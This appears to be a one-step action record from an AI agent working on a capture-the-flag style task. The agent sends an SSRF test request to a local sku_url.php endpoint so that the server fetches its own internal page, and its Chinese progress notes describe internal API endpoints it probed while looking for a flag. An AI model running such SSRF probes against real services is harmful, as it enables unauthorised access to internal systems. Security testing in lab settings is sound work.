# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if SSRF can fetch self page content","directly_call_identifier":"ssrf_self_request_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:8081/","redirect-times":3,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"content":"已完成3个内部API端点探测(/sku_transfer, /sku_validation, /sku_process)，均返回JSON数据，无flag","id":"explore_internal_api_endpoints","op":"done"},{"content":"测试url=http://127.0.0.1:8081/检查SSRF自请求","id":"ssrf_self_request","op":"doing"}]}
```

